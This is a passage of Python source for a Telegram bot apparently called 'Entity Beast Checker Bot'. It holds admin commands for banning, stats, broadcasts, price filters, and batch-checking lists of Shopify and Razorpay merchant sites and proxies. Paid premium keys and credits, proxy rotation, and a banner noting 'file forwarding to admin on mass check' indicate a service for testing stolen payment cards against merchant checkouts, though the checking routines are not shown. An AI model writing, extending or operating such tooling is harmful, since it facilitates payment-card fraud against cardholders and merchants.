        return await safe_send_message(event.chat_id, "❌ Usage: <code>/unban user_id</code>", parse_mode='html')
    try:
        target_id = int(args[1])
        unban_user(target_id)
        await safe_send_message(event.chat_id, f"✅ <b>User unbanned!</b>\n\nUser: <code>{target_id}</code>", parse_mode='html')
        try:
            await safe_send_message(target_id, "✅ <b>You have been unbanned!</b>", parse_mode='html')
        except:
            pass
    except:
        await safe_send_message(event.chat_id, "❌ Invalid user_id", parse_mode='html')

# --- /stats ---
@bot.on(events.NewMessage(pattern='/stats'))
async def stats_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    premium_keys = await redis_client.keys("premium_expiry:*")
    total_premium = len(premium_keys)
    premium_key_keys = await redis_client.keys("premium_key:*")
    total_keys = len(premium_key_keys)
    used_premium_keys = 0
    for k in premium_key_keys:
        data = await redis_client.get(k)
        if data:
            d = json.loads(data)
            if d.get("used"):
                used_premium_keys += 1
    credit_key_keys = await redis_client.keys("credit_key:*")
    total_credit_keys = len(credit_key_keys)
    used_credit_keys = 0
    for k in credit_key_keys:
        data = await redis_client.get(k)
        if data:
            d = json.loads(data)
            if d.get("used"):
                used_credit_keys += 1
    credit_keys_redis = await redis_client.keys("credits:*")
    total_credits = 0
    for k in credit_keys_redis:
        val = await redis_client.get(k)
        if val:
            total_credits += int(val)
    sites = load_sites()
    rz_sites = load_rz_sites()
    proxies = load_proxies()
    banned = load_banned_users()
    msg = f"<b>📊 Bot Statistics</b>\n\n"
    msg += f"<b>👥 Users:</b>\n• Premium Users: {total_premium}\n• Banned Users: {len(banned)}\n\n"
    msg += f"<b>💰 Credits:</b>\n• Total Credits Active: {total_credits}\n\n"
    msg += f"<b>🔑 Premium Keys:</b>\n• Total: {total_keys}\n• Used: {used_premium_keys}\n• Unused: {total_keys - used_premium_keys}\n\n"
    msg += f"<b>💎 Credit Keys:</b>\n• Total: {total_credit_keys}\n• Used: {used_credit_keys}\n• Unused: {total_credit_keys - used_credit_keys}\n\n"
    msg += f"<b>🌐 Data:</b>\n• Shopify Sites: {len(sites)}\n• Razorpay Sites: {len(rz_sites)}\n• Global Proxies: {len(proxies)}\n\n"
    msg += BOT_FOOTER
    await safe_send_message(event.chat_id, msg, parse_mode='html')

# --- /broadcast ---
@bot.on(events.NewMessage(pattern='/broadcast'))
async def broadcast_admin(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    broadcast_msg = event.message.text.replace('/broadcast', '', 1).strip()
    if not broadcast_msg:
        return await safe_send_message(event.chat_id, "❌ Usage: <code>/broadcast message</code>", parse_mode='html')
    all_user_ids = set()
    credit_keys_redis = await redis_client.keys("credits:*")
    for k in credit_keys_redis:
        uid = k.split(":")[1]
        try:
            all_user_ids.add(int(uid))
        except:
            pass
    premium_expiry_keys = await redis_client.keys("premium_expiry:*")
    for k in premium_expiry_keys:
        uid = k.split(":")[1]
        try:
            all_user_ids.add(int(uid))
        except:
            pass
    for aid in ADMIN_IDS:
        all_user_ids.add(aid)
    sent = 0
    failed = 0
    status_msg = await safe_send_message(event.chat_id, f"🔄 Broadcasting to {len(all_user_ids)} users...", parse_mode='html')
    for uid in all_user_ids:
        try:
            await safe_send_message(uid, f"📢 <b>Broadcast from Admin</b>\n\n{broadcast_msg}", parse_mode='html')
            sent += 1
        except:
            failed += 1
        await asyncio.sleep(0.1)
    await safe_edit_message(event.chat_id, status_msg.id, f"✅ <b>Broadcast Complete!</b>\n\nSent: {sent}\nFailed: {failed}", parse_mode='html')

# --- /filter (admin) ---
@bot.on(events.NewMessage(pattern='/filter'))
async def filter_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return await safe_send_message(event.chat_id, "🚫 You are banned!", parse_mode='html')
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    args = event.message.text.split()
    if len(args) != 2:
        filters_text = "\n".join([f"• <code>{key}</code> - {val['name']}" for key, val in SITE_FILTERS.items()])
        current = await get_user_filter(user_id)
        await safe_send_message(event.chat_id, f"<b>🎯 Site Price Filters</b>\n\n{filters_text}\n\n<b>Current Filter:</b> {SITE_FILTERS[current]['name']}\n\n<b>Usage:</b> <code>/filter under10</code>", parse_mode='html')
        return
    filter_key = args[1].lower()
    if filter_key not in SITE_FILTERS:
        await safe_send_message(event.chat_id, f"❌ Invalid filter. Use: {', '.join(SITE_FILTERS.keys())}", parse_mode='html')
        return
    await set_user_filter(user_id, filter_key)
    await safe_send_message(event.chat_id, f"✅ <b>Filter Updated!</b>\n\nNow using: {SITE_FILTERS[filter_key]['name']}", parse_mode='html')

# --- /site (admin) ---
@bot.on(events.NewMessage(pattern='/site'))
async def site_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    sites = load_sites()
    if not sites:
        return await safe_send_message(event.chat_id, "❌ `sites.txt` is empty.", parse_mode='html')
    proxies = load_proxies()
    if not proxies:
        return await safe_send_message(event.chat_id, "❌ No proxies available.", parse_mode='html')
    status_msg = await safe_send_message(event.chat_id, f"🔄 Checking {len(sites)} Shopify sites...", parse_mode='html')
    alive_sites = []
    dead_sites = []
    batch_size = 10
    try:
        for i in range(0, len(sites), batch_size):
            batch = sites[i:i + batch_size]
            fresh_proxies = load_proxies() or proxies
            tasks = [test_site(site, random.choice(fresh_proxies)) for site in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res['status'] == 'alive':
                    alive_sites.append(res['site'])
                else:
                    dead_sites.append(res['site'])
            await safe_edit_message(event.chat_id, status_msg.id, f"🔄 Checking Shopify sites...\n\n<b>Checked:</b> {len(alive_sites) + len(dead_sites)}/{len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Dead:</b> {len(dead_sites)}", parse_mode='html')
        async with aiofiles.open(SITES_FILE, 'w') as f:
            for site in alive_sites:
                await f.write(f"{site}\n")
        await safe_edit_message(event.chat_id, status_msg.id, f"✅ <b>Shopify Site Check Complete!</b>\n\n<b>Total:</b> {len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Removed:</b> {len(dead_sites)}", parse_mode='html')
    except Exception as e:
        await safe_edit_message(event.chat_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

# --- /rzsite (admin) ---
@bot.on(events.NewMessage(pattern='/rzsite'))
async def rz_site_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    sites = load_rz_sites()
    if not sites:
        return await safe_send_message(event.chat_id, "❌ `rzsites.txt` is empty.", parse_mode='html')
    proxies = load_proxies()
    if not proxies:
        return await safe_send_message(event.chat_id, "❌ No proxies available.", parse_mode='html')
    status_msg = await safe_send_message(event.chat_id, f"🔄 Checking {len(sites)} Razorpay sites...", parse_mode='html')
    alive_sites = []
    dead_sites = []
    batch_size = 10
    try:
        for i in range(0, len(sites), batch_size):
            batch = sites[i:i + batch_size]
            fresh_proxies = load_proxies() or proxies
            tasks = [test_rz_site(site, random.choice(fresh_proxies)) for site in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res['status'] == 'alive':
                    alive_sites.append(res['site'])
                else:
                    dead_sites.append(res['site'])
            await safe_edit_message(event.chat_id, status_msg.id, f"🔄 Checking Razorpay sites...\n\n<b>Checked:</b> {len(alive_sites) + len(dead_sites)}/{len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Dead:</b> {len(dead_sites)}", parse_mode='html')
        async with aiofiles.open(RZ_SITES_FILE, 'w') as f:
            for site in alive_sites:
                await f.write(f"{site}\n")
        await safe_edit_message(event.chat_id, status_msg.id, f"✅ <b>Razorpay Site Check Complete!</b>\n\n<b>Total:</b> {len(sites)}\n<b>Alive:</b> {len(alive_sites)}\n<b>Removed:</b> {len(dead_sites)}", parse_mode='html')
    except Exception as e:
        await safe_edit_message(event.chat_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

# --- /proxy (admin - tests global proxy.txt) ---
@bot.on(events.NewMessage(pattern='/proxy'))
async def proxy_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        return await safe_send_message(event.chat_id, "❌ <b>Admin only command!</b>", parse_mode='html')
    proxies = load_proxies()
    if not proxies:
        return await safe_send_message(event.chat_id, "❌ `proxy.txt` is empty.", parse_mode='html')
    status_msg = await safe_send_message(event.chat_id, f"🔄 Checking {len(proxies)} global proxies...", parse_mode='html')
    alive_proxies = []
    dead_proxies = []
    batch_size = 50
    try:
        for i in range(0, len(proxies), batch_size):
            batch = proxies[i:i + batch_size]
            tasks = [test_proxy(proxy) for proxy in batch]
            results = await asyncio.gather(*tasks)
            for res in results:
                if res['status'] == 'alive':
                    alive_proxies.append(res['proxy'])
                else:
                    dead_proxies.append(res['proxy'])
            await safe_edit_message(event.chat_id, status_msg.id, f"🔄 Checking proxies...\n\n<b>Checked:</b> {len(alive_proxies) + len(dead_proxies)}/{len(proxies)}\n<b>Alive:</b> {len(alive_proxies)}\n<b>Dead:</b> {len(dead_proxies)}", parse_mode='html')
        async with aiofiles.open(PROXY_FILE, 'w') as f:
            for proxy in alive_proxies:
                await f.write(f"{proxy}\n")
        await safe_edit_message(event.chat_id, status_msg.id, f"✅ <b>Proxy Check Complete!</b>\n\n<b>Total:</b> {len(proxies)}\n<b>Alive:</b> {len(alive_proxies)}\n<b>Removed:</b> {len(dead_proxies)}", parse_mode='html')
    except Exception as e:
        await safe_edit_message(event.chat_id, status_msg.id, f"❌ Error: {e}", parse_mode='html')

# ========== MAIN ==========
async def main():
    print("=" * 60)
    print("✅ Entity Beast Checker Bot Started (Premium UI)")
    print("📌 All menus use KeyboardButtonCallback with icon_custom_emoji_id")
    print("📌 Coloured buttons: 🟢🔵🟣🟡🟠🔴 premium emojis")
    print("📌 Per-user proxies stored in Redis")
    print("📌 Per-user price filter stored in Redis")
    print("📌 File forwarding to admin on mass check")
    print("📌 Admin commands preserved as text commands")
    print("📌 Rate limiter: 25 Telegram calls/sec")
    print("=" * 60)
    await bot.run_until_disconnected()

if __name__ == "__main__":
    with bot:
        bot.loop.run_until_complete(main())
